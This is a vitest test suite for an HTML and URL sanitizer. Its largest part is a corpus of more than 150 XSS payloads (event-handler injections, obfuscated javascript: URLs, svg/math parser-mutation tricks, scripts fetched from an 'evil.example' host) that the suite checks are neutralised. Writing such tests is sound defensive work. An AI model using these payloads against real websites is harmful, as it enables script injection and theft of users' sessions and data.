// @vitest-environment jsdom
import { describe, expect, it } from 'vitest';
import { sanitizeHtml, sanitizeUrl } from '@mimicak/pageloom-core';

const chr = (code: number) => String.fromCharCode(code);

describe('sanitizeUrl', () => {
  it('keeps safe URLs as written', () => {
    for (const url of [
      'https://example.com/a?b=1&c=2#d',
      'http://example.com',
      'HTTPS://EXAMPLE.COM/',
      '//cdn.example.com/x.png',
      '/relative/path?x=1&lt=2',
      'relative/path.html',
      '../up.png',
      './a:b',
      '#section',
      '?page=2',
      'mailto:someone@example.com?subject=Hi',
      'tel:+15551234567',
      'sms:+15551234567',
      '/search?q=javascript:alert(1)',
      '/path/data:image/png',
      'https://example.com/a b',
    ]) {
      expect(sanitizeUrl(url)).toBe(url);
    }
    expect(sanitizeUrl('  https://example.com/  ')).toBe('https://example.com/');
    expect(sanitizeUrl('https://exa\nmple.com/\tx')).toBe('https://example.com/x');
  });

  it('rejects script and other unsafe schemes', () => {
    for (const url of [
      'javascript:alert(1)',
      'JaVaScRiPt:alert(1)',
      'javascript://example.com/%0Aalert(1)',
      'vbscript:msgbox(1)',
      'VBScript:msgbox(1)',
      'livescript:x',
      'data:text/html,<script>alert(1)</script>',
      'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
      'data:,x',
      'blob:https://example.com/uuid',
      'file:///etc/passwd',
      'filesystem:https://example.com/temporary/x',
      'ftp://example.com/x',
      'ws://example.com',
      'view-source:https://example.com',
      'about:blank',
      'jar:https://example.com/x!/',
      'intent://scan/#Intent;scheme=zxing;end',
      'ms-msdt:/id',
      'unknown:thing',
    ]) {
      expect(sanitizeUrl(url), url).toBe('');
    }
  });

  it('rejects whitespace- and control-character-obfuscated schemes', () => {
    for (const url of [
      ' javascript:alert(1)',
      '\tjavascript:alert(1)',
      '\n\rjavascript:alert(1)',
      'java\tscript:alert(1)',
      'java\nscript:alert(1)',
      'java\r\nscript:alert(1)',
      'j\ta\tv\ta\ts\tc\tr\ti\tp\tt\t:alert(1)',
      'javascript\t:alert(1)',
      'javascript :alert(1)',
      `${chr(0)}javascript:alert(1)`,
      `java${chr(0)}script:alert(1)`,
      `${chr(1)}${chr(2)}${chr(0x1f)}javascript:alert(1)`,
      `${chr(0x7f)}javascript:alert(1)`,
      `${chr(0xa0)}javascript:alert(1)`,
      `${chr(0x2003)}javascript:alert(1)`,
      `${chr(0x200b)}javascript:alert(1)`,
      `java${chr(0x200b)}script:alert(1)`,
      `java${chr(0xad)}script:alert(1)`,
      `${chr(0x2028)}javascript:alert(1)`,
      `${chr(0xfeff)}javascript:alert(1)`,
      `${chr(0x3000)}vbscript:x`,
    ]) {
      expect(sanitizeUrl(url), JSON.stringify(url)).toBe('');
    }
  });

  it('rejects entity-obfuscated schemes', () => {
    for (const url of [
      '&#106;avascript:alert(1)',
      '&#x6A;avascript:alert(1)',
      '&#X6a;avascript:alert(1)',
      '&#0000106avascript:alert(1)',
      '&#106&#97&#118&#97&#115&#99&#114&#105&#112&#116&#58alert(1)',
      '&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A;alert(1)',
      'javascript&#58;alert(1)',
      'javascript&#x3A;alert(1)',
      'javascript&colon;alert(1)',
      'javascript&COLON;alert(1)',
      'java&Tab;script:alert(1)',
      'java&NewLine;script:alert(1)',
      'java&#9;script:alert(1)',
      'java&#x0A;script:alert(1)',
      'java&#x0D;script:alert(1)',
      '&#32;javascript:alert(1)',
      '&#1;javascript:alert(1)',
      '&nbsp;javascript:alert(1)',
      'javascript&amp;colon;alert(1)',
      'javascript&amp;#58;alert(1)',
      '&amp;#106;avascript:alert(1)',
      'data&colon;text/html,<script>alert(1)</script>',
      'vbscript&#58;msgbox(1)',
    ]) {
      expect(sanitizeUrl(url), url).toBe('');
    }
  });

  it('returns the decoded form when a safe scheme was only visible after decoding', () => {
    expect(sanitizeUrl('https&#58;//example.com/')).toBe('https://example.com/');
    expect(sanitizeUrl('https://example.com/?a=1&amp;b=2')).toBe('https://example.com/?a=1&amp;b=2');
  });

  it('accepts data: URLs only for raster images and only when asked', () => {
    const png = 'data:image/png;base64,iVBORw0KGgo=';
    expect(sanitizeUrl(png)).toBe('');
    expect(sanitizeUrl(png, { allowDataImages: false })).toBe('');
    expect(sanitizeUrl(png, { allowDataImages: true })).toBe(png);
    expect(sanitizeUrl('DATA:IMAGE/JPEG;base64,/9j/4AAQ', { allowDataImages: true })).toBe('DATA:IMAGE/JPEG;base64,/9j/4AAQ');
    expect(sanitizeUrl('data:image/webp;charset=utf-8;base64,AAAA', { allowDataImages: true })).not.toBe('');
    for (const url of [
      'data:image/svg+xml,<svg onload=alert(1)>',
      'data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+',
      'data:text/html,<script>alert(1)</script>',
      'data:text/html;image/png,<script>alert(1)</script>',
      'data:image/png',
      'data:application/javascript,alert(1)',
      'data:,image/png',
    ]) {
      expect(sanitizeUrl(url, { allowDataImages: true }), url).toBe('');
    }
    expect(sanitizeUrl('javascript:alert(1)', { allowDataImages: true })).toBe('');
  });

  it('handles non-strings and empties', () => {
    expect(sanitizeUrl('')).toBe('');
    expect(sanitizeUrl('   ')).toBe('');
    expect(sanitizeUrl(undefined as never)).toBe('');
    expect(sanitizeUrl({ toString: () => 'javascript:alert(1)' } as never)).toBe('');
  });
});

describe('sanitizeHtml: allowed content', () => {
  it('keeps formatting markup untouched', () => {
    for (const html of [
      '<p>Hello <strong>bold</strong> and <em>italic</em> <u>u</u> <s>s</s> <code>x</code></p>',
      '<h2>Title</h2><ul><li>One</li><li>Two</li></ul><ol start="3" type="a"><li value="5">x</li></ol>',
      '<blockquote cite="https://example.com/">Quote</blockquote><hr><pre>a\n  b</pre>',
      '<table><thead><tr><th scope="col" colspan="2">H</th></tr></thead><tbody><tr><td rowspan="2">c</td></tr></tbody></table>',
      '<p>Line<br>break &amp; entity &nbsp; &copy; &#169; &#xA9; &lt;tag&gt;</p>',
      '<a href="https://example.com/?a=1&amp;b=2" title="A &quot;title&quot;">link</a>',
      '<a href="/relative#x">a</a><a href="mailto:me@example.com">b</a><a href="tel:+1555">c</a>',
      '<img src="/a.png" alt="An image" width="100" height="50" loading="lazy">',
      '<span class="lead big" lang="en" dir="rtl" role="note" aria-label="x" aria-hidden="true">x</span>',
      '<figure><img src="https://example.com/a.jpg"><figcaption>Cap</figcaption></figure>',
    ]) {
      expect(sanitizeHtml(html)).toBe(html);
    }
  });

  it('keeps safe inline styles and drops unsafe ones', () => {
    expect(sanitizeHtml('<p style="color: red; text-align:center;font-size:1.2em">x</p>')).toBe(
      '<p style="color:red;text-align:center;font-size:1.2em">x</p>',
    );
    expect(sanitizeHtml('<span style="color:rgb(0, 0, 0);font-family:\'Varela Round\', serif">x</span>')).toBe(
      '<span style="color:rgb(0, 0, 0);font-family:\'Varela Round\', serif">x</span>',
    );
    for (const style of [
      'background:url(javascript:alert(1))',
      'background-image:url(https://evil.example/x.png)',
      'width:expression(alert(1))',
      'position:fixed;top:0;left:0',
      'color:red;behavior:url(x.htc)',
      '-moz-binding:url(x.xml#x)',
      'color:\\72 ed',
      'color:var(--x)',
      'width:attr(data-x)',
      'color:red/**/;position:fixed',
      'color&colon;red;position&colon;fixed',
    ]) {
      const out = sanitizeHtml(`<p style="${style}">x</p>`);
      expect(out, style).not.toMatch(/url|expression|position|behavior|binding|var\(|attr\(|\\/i);
    }
    expect(sanitizeHtml('<p style="position:fixed">x</p>')).toBe('<p>x</p>');
  });

  it('adds rel to links that open a new tab and filters target', () => {
    expect(sanitizeHtml('<a href="https://example.com" target="_blank">x</a>')).toBe(
      '<a href="https://example.com" target="_blank" rel="noopener noreferrer">x</a>',
    );
    expect(sanitizeHtml('<a href="/x" target="_BLANK" rel="nofollow NOOPENER">x</a>')).toBe(
      '<a href="/x" target="_blank" rel="nofollow noopener noreferrer">x</a>',
    );
    expect(sanitizeHtml('<a href="/x" target="_top" rel="nofollow">x</a>')).toBe('<a href="/x" rel="nofollow">x</a>');
    expect(sanitizeHtml('<a href="/x" target="evil-frame">x</a>')).toBe('<a href="/x">x</a>');
  });

  it('filters srcset candidates', () => {
    expect(sanitizeHtml('<img src="/a.png" srcset="/a.png 1x, javascript:alert(1) 2x, /b.png 640w, /c.png bad">')).toBe(
      '<img src="/a.png" srcset="/a.png 1x, /b.png 640w">',
    );
  });

  it('allows data: images in img but nowhere else', () => {
    expect(sanitizeHtml('<img src="data:image/png;base64,AAAA">')).toBe('<img src="data:image/png;base64,AAAA">');
    expect(sanitizeHtml('<img src="data:image/svg+xml,<svg onload=alert(1)>">')).toBe('<img>');
    expect(sanitizeHtml('<a href="data:image/png;base64,AAAA">x</a>')).toBe('<a>x</a>');
  });

  it('unwraps unknown tags and keeps their text', () => {
    expect(sanitizeHtml('<font color="red">a</font><center>b</center><form action="/x"><input value="v">c</form>')).toBe('abc');
    expect(sanitizeHtml('<custom-element onclick="x">text</custom-element>')).toBe('text');
    expect(sanitizeHtml('<body onload="x"><main>text</main></body>')).toBe('text');
  });

  it('escapes loose text', () => {
    expect(sanitizeHtml('1 < 2 && 3 > 2')).toBe('1 &lt; 2 &amp;&amp; 3 &gt; 2');
    expect(sanitizeHtml('a <3 b')).toBe('a &lt;3 b');
    expect(sanitizeHtml('AT&T &bogus &#; &#x; &amp;')).toBe('AT&amp;T &amp;bogus &amp;#; &amp;#x; &amp;');
    expect(sanitizeHtml('<')).toBe('&lt;');
    expect(sanitizeHtml('plain')).toBe('plain');
  });

  it('balances tags', () => {
    expect(sanitizeHtml('<p>one<p>two')).toBe('<p>one<p>two</p></p>');
    expect(sanitizeHtml('<b><i>x</b></i>')).toBe('<b><i>x</i></b>');
    expect(sanitizeHtml('</p>stray</div>')).toBe('stray');
    expect(sanitizeHtml('<br/><hr /><img src="/a.png"/></br>')).toBe('<br><hr><img src="/a.png">');
    expect(sanitizeHtml('<P CLASS="x">Upper</P>')).toBe('<p class="x">Upper</p>');
  });

  it('survives very deep nesting and long input', () => {
    const deep = '<div>'.repeat(5000) + 'x' + '</div>'.repeat(5000);
    const out = sanitizeHtml(deep);
    expect(out.match(/<div>/g)).toHaveLength(128);
    expect(out.match(/<\/div>/g)).toHaveLength(128);
    expect(sanitizeHtml('<'.repeat(100000))).toHaveLength(400000);
    expect(sanitizeHtml(`<a ${'x '.repeat(50000)}`)).toBe('');
  });

  it('handles non-strings', () => {
    expect(sanitizeHtml('')).toBe('');
    expect(sanitizeHtml(undefined as never)).toBe('');
    expect(sanitizeHtml(42 as never)).toBe('');
  });
});

describe('sanitizeHtml: removal', () => {
  it('removes dangerous elements with their content', () => {
    expect(sanitizeHtml('a<script>alert(1)</script>b')).toBe('ab');
    expect(sanitizeHtml('a<SCRIPT SRC="//evil.example/x.js"></SCRIPT>b')).toBe('ab');
    // Like a browser, the element ends at the first end tag, wherever it is.
    expect(sanitizeHtml('a<script>alert("</script>")</script>b')).toBe('a")b');
    expect(sanitizeHtml('a<script>alert("</scr" + "ipt>")</script>b')).toBe('ab');
    expect(sanitizeHtml('a<style>p{color:red}</style>b')).toBe('ab');
    expect(sanitizeHtml('a<iframe src="https://evil.example"></iframe>b')).toBe('ab');
    expect(sanitizeHtml('a<svg><circle r="1"/><script>alert(1)</script></svg>b')).toBe('ab');
    expect(sanitizeHtml('a<math><mi>x</mi></math>b')).toBe('ab');
    expect(sanitizeHtml('a<object data="x"><param name="a"></object>b')).toBe('ab');
    expect(sanitizeHtml('a<textarea><b>x</b></textarea>b')).toBe('ab');
    expect(sanitizeHtml('a<noscript><p>x</p></noscript>b')).toBe('ab');
    expect(sanitizeHtml('a<template><img src=x onerror=alert(1)></template>b')).toBe('ab');
    expect(sanitizeHtml('a<title>t</title><select><option>o</option></select>b')).toBe('ab');
  });

  it('removes the rest of the input after an unclosed dangerous element, tag or comment', () => {
    expect(sanitizeHtml('safe<script>alert(1)')).toBe('safe');
    expect(sanitizeHtml('safe<style>*{display:none}')).toBe('safe');
    expect(sanitizeHtml('safe<img src="x" onerror="alert(1)"')).toBe('safe');
    expect(sanitizeHtml('safe<a href="x')).toBe('safe');
    expect(sanitizeHtml('safe<a href=')).toBe('safe');
    expect(sanitizeHtml('safe<!-- never closed <b>x</b>')).toBe('safe');
    expect(sanitizeHtml('safe</a')).toBe('safe');
    expect(sanitizeHtml('<p>safe<iframe src=x')).toBe('<p>safe</p>');
  });

  it('removes comments, doctypes, CDATA and processing instructions', () => {
    expect(sanitizeHtml('a<!-- c -->b')).toBe('ab');
    expect(sanitizeHtml('a<!--><script>alert(1)</script>-->b')).toBe('ab');
    expect(sanitizeHtml('a<!--[if IE]><script>alert(1)</script><![endif]-->b')).toBe('ab');
    expect(sanitizeHtml('<!DOCTYPE html>a<?php echo 1 ?>b<![CDATA[x]]>c</>d')).toBe('abcd');
  });

  it('removes event handlers and other unlisted attributes', () => {
    expect(sanitizeHtml('<p onclick="alert(1)" ONMOUSEOVER=alert(2) onfocus=\'alert(3)\' id="x" name="y" data-lm-id="z" contenteditable tabindex="0">x</p>')).toBe('<p>x</p>');
    expect(sanitizeHtml('<img src="/a.png" onerror="alert(1)" onload=alert(2)>')).toBe('<img src="/a.png">');
    expect(sanitizeHtml('<a href="/x" ping="https://evil.example" download formaction="javascript:alert(1)">x</a>')).toBe('<a href="/x">x</a>');
    expect(sanitizeHtml('<td background="javascript:alert(1)" width="5">x</td>')).toBe('<td>x</td>');
    expect(sanitizeHtml('<p class="a" class="b" CLASS="c">x</p>')).toBe('<p class="a">x</p>');
    expect(sanitizeHtml('<img width="100%" height="1e9" src="/a.png">')).toBe('<img width="100%" src="/a.png">');
  });

  it('removes unsafe URLs from links and images', () => {
    for (const href of [
      'javascript:alert(1)',
      'JAVASCRIPT:alert(1)',
      ' javascript:alert(1)',
      'java\tscript:alert(1)',
      'java&#x09;script:alert(1)',
      'java&#10;script:alert(1)',
      '&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)',
      '&#x6A;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3A;alert(1)',
      '&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058alert(1)',
      'javascript&colon;alert(1)',
      'java&Tab;script&colon;alert(1)',
      '&#14; javascript:alert(1)',
      'vbscript:msgbox(1)',
      'data:text/html,<script>alert(1)</script>',
      'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
    ]) {
      expect(sanitizeHtml(`<a href="${href}">x</a>`), href).toBe('<a>x</a>');
      expect(sanitizeHtml(`<a href='${href}'>x</a>`), href).toBe('<a>x</a>');
      expect(sanitizeHtml(`<img src="${href}">`), href).toBe('<img>');
      expect(sanitizeHtml(`<blockquote cite="${href}">x</blockquote>`), href).toBe('<blockquote>x</blockquote>');
    }
    expect(sanitizeHtml('<a href=javascript:alert(1)>x</a>')).toBe('<a>x</a>');
    expect(sanitizeHtml(`<a href="java${chr(0)}script:alert(1)">x</a>`)).toBe('<a>x</a>');
  });

  it('re-escapes attribute values so they cannot leave the attribute', () => {
    expect(sanitizeHtml('<a href=\'/x"onmouseover="alert(1)\'>x</a>')).toBe('<a href="/x&quot;onmouseover=&quot;alert(1)">x</a>');
    expect(sanitizeHtml('<img alt=\'"><script>alert(1)</script>\' src="/a.png">')).toBe(
      '<img alt="&quot;&gt;&lt;script&gt;alert(1)&lt;/script&gt;" src="/a.png">',
    );
    expect(sanitizeHtml('<a href="/x?a=&quot;&gt;&lt;script&gt;" title=x>y</a>')).toBe(
      '<a href="/x?a=&quot;&gt;&lt;script&gt;" title="x">y</a>',
    );
    expect(sanitizeHtml('<p title="a&#34;b" class=`x`>y</p>')).toBe('<p title="a&#34;b" class="`x`">y</p>');
  });
});

/**
 * Known XSS vectors. Each one is sanitised, parsed by a real HTML parser and inspected: the result
 * must contain no element outside the allow-list, no event-handler attribute and no script URL.
 */
const XSS_VECTORS: string[] = [
  '<script>alert(1)</script>',
  '<ScRiPt>alert(1)</sCrIpT>',
  '<script src=//evil.example/x.js></script>',
  '<script >alert(1)</script >',
  '<script\n>alert(1)</script\n>',
  '<script/x>alert(1)</script>',
  '<script>alert(1)</script',
  '<script>alert(1)//',
  '<<script>alert(1);//<</script>',
  '<scr<script>ipt>alert(1)</scr</script>ipt>',
  '<scr\0ipt>alert(1)</scr\0ipt>',
  '<img src=x onerror=alert(1)>',
  '<img src=x onerror="alert(1)">',
  '<img src=x onerror=\'alert(1)\'>',
  '<img/src=x/onerror=alert(1)>',
  '<img src=x:alert(1) onerror=eval(src)>',
  '<img """><script>alert(1)</script>">',
  '<img src="x" onerror="alert(1)"',
  '<img src=`x`onerror=alert(1)>',
  '<img src=x\tonerror\t=\talert(1)>',
  '<img src=x\nonerror\n=\nalert(1)>',
  '<img src=x onerror\x0b=alert(1)>',
  '<img src=x oNeRrOr=alert(1)>',
  '<img src="javascript:alert(1)">',
  '<img dynsrc="javascript:alert(1)" lowsrc="javascript:alert(1)">',
  '<img src="/a.png" srcset="javascript:alert(1) 1x">',
  '<image src=x onerror=alert(1)>',
  '<svg onload=alert(1)>',
  '<svg/onload=alert(1)>',
  '<svg><script>alert(1)</script></svg>',
  '<svg><script xlink:href="data:,alert(1)"></script></svg>',
  '<svg><a xlink:href="javascript:alert(1)"><text x="20" y="20">x</text></a></svg>',
  '<svg><animate onbegin=alert(1) attributeName=x dur=1s>',
  '<svg><set attributeName="href" to="javascript:alert(1)"/></svg>',
  '<svg><foreignObject><iframe srcdoc="<script>alert(1)</script>"></iframe></foreignObject></svg>',
  '<svg><style><img src=x onerror=alert(1)></style></svg>',
  '<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">',
  '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;">',
  '<math href="javascript:alert(1)">x</math>',
  '<math><mi xlink:href="data:x,<script>alert(1)</script>">x</mi></math>',
  '<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>',
  '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
  '<textarea><img src=x onerror=alert(1)></textarea>',
  '</textarea><img src=x onerror=alert(1)>',
  '<title><img src=x onerror=alert(1)></title>',
  '<xmp><img src=x onerror=alert(1)></xmp>',
  '<plaintext><img src=x onerror=alert(1)>',
  '<listing><img src=x onerror=alert(1)></listing>',
  '<template><img src=x onerror=alert(1)></template>',
  '<iframe src="javascript:alert(1)"></iframe>',
  '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
  '<iframe src=x onload=alert(1)>',
  '<embed src="javascript:alert(1)">',
  '<object data="javascript:alert(1)"></object>',
  '<object type="text/x-scriptlet" data="https://evil.example/x.sct"></object>',
  '<applet code="x.class"></applet>',
  '<base href="javascript:alert(1)//">',
  '<link rel="stylesheet" href="javascript:alert(1)">',
  '<link rel=import href="data:text/html,<script>alert(1)</script>">',
  '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">',
  '<meta charset="x-imap4-modified-utf7">&ADz&AGn&AG0&AEf&ACA&AHM&AHI&AGO&AD0&AGn&ACA&AG8Abg',
  '<body onload=alert(1)>',
  '<body background="javascript:alert(1)">',
  '<html onmouseover=alert(1)>',
  '<frameset onload=alert(1)>',
  '<form action="javascript:alert(1)"><input type=submit></form>',
  '<form><button formaction="javascript:alert(1)">x</button></form>',
  '<input onfocus=alert(1) autofocus>',
  '<input type="image" src="x" onerror="alert(1)">',
  '<select onfocus=alert(1) autofocus>',
  '<textarea onfocus=alert(1) autofocus>',
  '<keygen onfocus=alert(1) autofocus>',
  '<video><source onerror="alert(1)">',
  '<video src=x onerror=alert(1)>',
  '<audio src=x onerror=alert(1)>',
  '<video poster="javascript:alert(1)">',
  '<details open ontoggle=alert(1)>',
  '<marquee onstart=alert(1)>',
  '<isindex type=image src=1 onerror=alert(1)>',
  '<bgsound src="javascript:alert(1)">',
  '<div style="background:url(javascript:alert(1))">',
  '<div style="width:expression(alert(1))">',
  '<div style="behavior:url(x.htc)">',
  '<div style="-moz-binding:url(https://evil.example/x.xml#x)">',
  '<p style="x:\\65xpression(alert(1))">',
  '<style>@import "javascript:alert(1)";</style>',
  '<style>*{background:url("javascript:alert(1)")}</style>',
  '<style><img src="</style><img src=x onerror=alert(1)//">',
  '<table background="javascript:alert(1)">',
  '<td background="javascript:alert(1)">',
  '<a href="javascript:alert(1)">x</a>',
  '<a href="jAvAsCrIpT:alert(1)">x</a>',
  '<a href=" javascript:alert(1)">x</a>',
  '<a href="\tjavascript:alert(1)">x</a>',
  '<a href="java\tscript:alert(1)">x</a>',
  '<a href="java\nscript:alert(1)">x</a>',
  '<a href="java\rscript:alert(1)">x</a>',
  '<a href="java&#9;script:alert(1)">x</a>',
  '<a href="java&#x0a;script:alert(1)">x</a>',
  '<a href="&#106;avascript:alert(1)">x</a>',
  '<a href="&#x6a;avascript:alert(1)">x</a>',
  '<a href="&#0000106avascript:alert(1)">x</a>',
  '<a href="javascript&#58;alert(1)">x</a>',
  '<a href="javascript&colon;alert(1)">x</a>',
  '<a href="&#1;javascript:alert(1)">x</a>',
  '<a href="&Tab;javascript:alert(1)">x</a>',
  '<a href="vbscript:msgbox(1)">x</a>',
  '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>',
  '<a href="data:text/html,<script>alert(1)</script>">x</a>',
  '<a href="feed:javascript:alert(1)">x</a>',
  '<a href="javascript:alert(1)" href="/safe">x</a>',
  '<a href="/safe" href="javascript:alert(1)">x</a>',
  '<a href=javascript:alert(1)>x</a>',
  '<a href=javascript&colon;alert(1)>x</a>',
  '<a xlink:href="javascript:alert(1)">x</a>',
  '<a href="/x" onclick=alert(1)>x</a>',
  '<a href="/x" onmouseover="alert(1)">x</a>',
  '<a href="/x"onmouseover="alert(1)">x</a>',
  '<a href="/x"/onmouseover="alert(1)">x</a>',
  '<a href="/x" style="position:fixed;top:0;left:0;width:100%;height:100%">x</a>',
  '<a href="https://example.com" target="_blank" rel="opener">x</a>',
  '<a id="__LM_EDITOR_BRIDGE__" name="__LM_EDITOR_BRIDGE__" href="/x">clobber</a>',
  '<img name="body" id="cookie" src="/a.png">',
  '<form id="x"><input name="attributes"></form>',
  '<p data-lm-id="spoofed" data-lm-root="home">x</p>',
  '<b onmouseover=alert(1)>x</b>',
  '<b/onmouseover=alert(1)>x</b>',
  '<p onpointerenter=alert(1) onanimationstart=alert(1) onbeforetoggle=alert(1)>x</p>',
  '<div contenteditable onfocus=alert(1) tabindex=0 autofocus>x</div>',
  '<!--><script>alert(1)</script>-->',
  '<!---><script>alert(1)</script>-->',
  '<!-- --!><script>alert(1)</script>-->',
  '<!--<img src="--><img src=x onerror=alert(1)//">',
  '<comment><img src="</comment><img src=x onerror=alert(1)//">',
  '<![CDATA[<script>alert(1)</script>]]>',
  '<?xml version="1.0"?><script>alert(1)</script>',
  '<? foo="><script>alert(1)</script>">',
  '<! foo="><script>alert(1)</script>">',
  '</ foo="><script>alert(1)</script>">',
  '<p title="</p><script>alert(1)</script>">x</p>',
  '<p title=\'</p><img src=x onerror=alert(1)>\'>x</p>',
  '<a href="/x" title="&quot; onmouseover=&quot;alert(1)">x</a>',
  '<a href="/x&quot; onmouseover=&quot;alert(1)">x</a>',
  '<a href=\'/x\' title=\'"onmouseover=alert(1) x="\'>x</a>',
  '<a href="/x" title=`` onmouseover=alert(1)>x</a>',
  '<img alt="`><img src=x onerror=alert(1)>" src="/a.png">',
  '<img src="/a.png" alt="x" =onerror="alert(1)">',
  '<img src="/a.png" "onerror"="alert(1)">',
  '<p =onclick=alert(1)>x</p>',
  '"><script>alert(1)</script>',
  '\'><img src=x onerror=alert(1)>',
  '</p></div><script>alert(1)</script>',
  '&lt;script&gt;alert(1)&lt;/script&gt;',
  '&#60;script&#62;alert(1)&#60;/script&#62;',
  '&#x3C;img src=x onerror=alert(1)&#x3E;',
  '\u003cscript\u003ealert(1)\u003c/script\u003e',
  '<a href="javascript:alert(1)"><img src="/a.png" onerror="alert(1)"></a><script>alert(1)</script><p onclick="alert(1)">ok</p>',
  '<table><tr><td><script>alert(1)</script></td></tr></table>',
  '<table><caption><svg onload=alert(1)></caption></table>',
  '<ul><li><iframe src="javascript:alert(1)"></li></ul>',
  '<p><svg><p><style><!--</style><img src onerror=alert(1)>-->',
  '<div><span><b><i><u><s><a href="javascript:alert(1)" onclick="alert(1)">deep</a>',
  '<script>alert(1)</script><script>alert(2)',
  '<SCRIPT/SRC="//evil.example/x.js"></SCRIPT>',
  '<script type="module">import("//evil.example/x.js")</script>',
  '<portal src="https://evil.example"></portal>',
  '<dialog open onclose=alert(1)>x</dialog>',
  '<slot onslotchange=alert(1)></slot>',
  '<canvas onwebglcontextlost=alert(1)></canvas>',
  '<map name="m"><area shape="rect" coords="0,0,9,9" href="javascript:alert(1)"></map>',
  '<button onclick=alert(1) popovertarget=x>x</button>',
  '<x onclick=alert(1)>x</x>',
  '<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1)</x:script>',
  '<script&#32;>alert(1)</script>',
  '<%<script>alert(1)</script>',
  '<img src=x:x onerror=alert(1) //',
  '<a href="javascript:alert(1)"',
  '<p>ok</p><img src=x onerror=alert(1)',
];

const ALLOWED = new Set([
  'a', 'abbr', 'address', 'b', 'blockquote', 'br', 'caption', 'cite', 'code', 'col', 'colgroup', 'dd', 'del', 'div',
  'dl', 'dt', 'em', 'figcaption', 'figure', 'h1', 'h2', 'h3', 'h4', 'h5', 'h6', 'hr', 'i', 'img', 'ins', 'kbd', 'li',
  'mark', 'ol', 'p', 'pre', 'q', 's', 'samp', 'small', 'span', 'strong', 'sub', 'sup', 'table', 'tbody', 'td',
  'tfoot', 'th', 'thead', 'time', 'tr', 'u', 'ul', 'var', 'wbr',
]);
const URL_ATTRIBUTES = ['href', 'src', 'cite', 'srcset', 'action', 'formaction', 'data', 'poster', 'background', 'xlink:href'];

function inspect(html: string): string[] {
  const problems: string[] = [];
  const template = document.createElement('template');
  template.innerHTML = html;
  const container = document.createElement('div');
  container.appendChild(template.content.cloneNode(true));
  for (const element of Array.from(container.querySelectorAll('*'))) {
    const tag = element.tagName.toLowerCase();
    if (!ALLOWED.has(tag)) problems.push(`element <${tag}>`);
    if (element.namespaceURI !== 'http://www.w3.org/1999/xhtml') problems.push(`foreign element <${tag}>`);
    for (const attribute of Array.from(element.attributes)) {
      const name = attribute.name.toLowerCase();
      if (name.startsWith('on')) problems.push(`handler ${name}`);
      if (name === 'id' || name === 'name' || name.startsWith('data-')) problems.push(`attribute ${name}`);
      if (URL_ATTRIBUTES.includes(name)) {
        const value = attribute.value.replace(/[\u0000-\u0020]+/g, '').toLowerCase();
        if (/^(javascript|vbscript|data:(?!image\/(png|jpe?g|gif|webp))|feed):?/.test(value) && /^[a-z]+:/.test(value)) {
          problems.push(`url ${name}=${attribute.value}`);
        }
      }
      if (name === 'style' && /url|expression|binding|behavior|position|\\/i.test(attribute.value)) {
        problems.push(`style ${attribute.value}`);
      }
    }
    if (tag === 'a' && element.getAttribute('target') === '_blank' && !/noopener/.test(element.getAttribute('rel') ?? '')) {
      problems.push('target=_blank without noopener');
    }
  }
  return problems;
}

describe('sanitizeHtml: XSS vectors', () => {
  it('has a meaningful corpus', () => {
    expect(XSS_VECTORS.length).toBeGreaterThan(150);
  });

  it.each(XSS_VECTORS.map((vector, index) => [index, vector] as const))('neutralises vector %i', (_index, vector) => {
    const out = sanitizeHtml(vector);
    expect(inspect(out)).toEqual([]);
    expect(out).not.toMatch(/<\s*\/?\s*(script|style|iframe|svg|math|object|embed|form|input|base|link|meta)\b/i);
    // A real parser must read the output back to exactly the same markup: nothing is left to mutate.
    const template = document.createElement('template');
    template.innerHTML = out;
    const reparsed = document.createElement('div');
    reparsed.appendChild(template.content.cloneNode(true));
    expect(inspect(reparsed.innerHTML)).toEqual([]);
  });

  it('is idempotent on its own output', () => {
    for (const vector of XSS_VECTORS) {
      const once = sanitizeHtml(vector);
      expect(sanitizeHtml(once)).toBe(once);
    }
  });

  it('never emits a tag that carries an event handler, for any vector', () => {
    for (const vector of XSS_VECTORS) {
      const tags = sanitizeHtml(vector).match(/<[a-z][^>]*>/gi) ?? [];
      for (const tag of tags) {
        const withoutValues = tag.replace(/"[^"]*"/g, '""');
        expect(withoutValues, vector).not.toMatch(/\son[a-z]+/i);
        expect(withoutValues, vector).toMatch(/^<[a-z0-9]+( [a-z-]+="")*>$/);
      }
    }
  });
});
